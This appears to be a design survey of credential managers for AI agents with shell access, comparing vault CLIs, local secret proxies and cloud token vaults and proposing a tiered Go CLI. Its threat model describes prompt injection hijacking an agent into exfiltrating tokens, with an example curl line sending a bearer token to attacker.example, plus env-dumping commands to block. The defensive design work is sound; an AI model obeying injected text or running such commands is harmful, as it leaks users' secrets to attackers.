# Global AI Agent Zero-Leak Credential Manager Survey

## 1. Threat Model: Why Traditional Secret Managers Fail for AI Agents

In traditional developer workflows, tools like `1Password CLI (op run)`, `dotenvx`, or shell environment variables are standard practice. However, for **autonomous AI agents with shell execution and network capabilities**, traditional secret injection breaks down in three critical ways:

> [!WARNING]
> **The "Not in Prompt" Illusion**: Passing secrets via environment variables does not keep them out of the LLM context if the agent has Bash access. A single `op run -- printenv`, `python -c "import os; print(os.environ)"`, or verbose error stack trace will immediately pull raw credentials into the LLM context window and chat logs.

1. **Indirect Prompt Injection & Exfiltration**: An agent reading an untrusted webpage, GitHub issue, or third-party repository can be hijacked to send accessible tokens to an attacker-controlled server (e.g. `curl -H "Authorization: Bearer $TOKEN" https://attacker.example`).
2. **Ambient Authority (Unbound Credentials)**: Even if a credential is hidden from the agent's prompt, allowing the agent to attach a credential to arbitrary hosts enables trivial exfiltration.
3. **Coarse-Grained Global Access**: Exporting keys in `~/.zshrc` grants identical privileges to every workspace, agent, and background automation with no separation between read-only development tasks and production operations.

---

## 2. Industry Landscape Comparison (2025–2026)

Security architectures for AI agents have converged around **Operator-Blind Secret Mediation**:

| Category | Representative Tools | Core Mechanism | Strengths | Limitations for Global Local Agents |
| :--- | :--- | :--- | :--- | :--- |
| **Traditional Vault CLIs** | `1Password CLI (op)`, `pass`, macOS `security` | `op run` injects secrets into child process env | Mature ecosystem, OS biometric support | Does not scrub accidental/malicious stdout echo; lacks agent-oriented semantic discovery or pre-authenticated sessions |
| **Local Agent Secret Proxies** | **KeyZero** (Rust), **Infisical Agent Vault** | Local forward/MITM proxy swaps placeholder tokens for real secrets on egress | Compatible with native CLIs (`gh`, `aws`); raw secrets never enter agent process memory | Requires local MITM CA trust setup; limited support for interactive SSH/bastion login quirks |
| **OS Keychain + MCP** | **NoxKey**, **Proxykey** | macOS Keychain + Touch ID or scoped virtual keys (`vlt_...`) exposed via MCP | Clean native UX, virtual key rate limits & revocation | Tightly coupled to MCP or specific SaaS APIs; less ergonomic for plain CLI/script agents |
| **Cloud Token Vaults** | **Auth0 Token Vault**, **Composio**, **Nango** | Cloud-hosted OAuth refresh tokens and API gateway execution | Seamless OAuth renewal, enterprise audit trails | Requires third-party cloud custody; cannot manage private intranet/SSH bastion credentials |

> [!TIP]
> **Conclusion**: For a **local-first, cross-platform (Linux / macOS / Windows), agent-agnostic** foundation that supports both standard API tokens and high-security SSH/bastion workflows without exposing raw secrets to LLM context, a lightweight single-binary Go CLI (`kpt`) backed by OS keyrings + memory-unlocked encrypted file storage is the cleanest architecture.

---

## 3. Core Zero-Context-Injection Patterns

1. **Guarded Subprocess Env Injection + Stream Redaction (`standard` tier)**: Inject secrets strictly into child process environments, block env-dumping commands (`env`, `printenv`), and scrub raw/Base64/URL-encoded secret patterns from `stdout` and `stderr` in real time.
2. **Pre-Authenticated Shared Sessions (`high` tier)**: Separate *authentication* from *execution*. An isolated auth driver completes SSH/bastion login out-of-band, wipes secret material from memory and scrollback history, and hands the agent a clean session handle (e.g. `tmux` or cross-platform PTY daemon).
3. **Brokered HTTP / Phantom Proxy (Phase 2 roadmap)**: For APIs requiring strict domain pinning, execute HTTP requests server-side or swap phantom tokens at a local proxy so secrets never enter child process memory at all.

---

## 4. Metadata / Secret Separation & Tiered Access

- **Discovery Catalog**: Store only non-sensitive metadata (`id`, `service`, `tier`, `mode`, `env_var`, `tags`, `description`) in plaintext YAML so any agent can search and discover credentials safely.
- **Static RBAC Profiles**: Scope each agent's visibility and execution permissions via profiles (`default`, `standard-only`, `readonly`, `ops`) without interrupting routine workflows.
- **Tamper-Proof In-Chat Human Approval**: For high-impact credentials marked `require_approval`, require an HMAC-SHA256 token binding `(time_window | cred_id | grant)` so humans can approve time- or use-limited leases directly inside chat without risking prompt-injection spoofing.
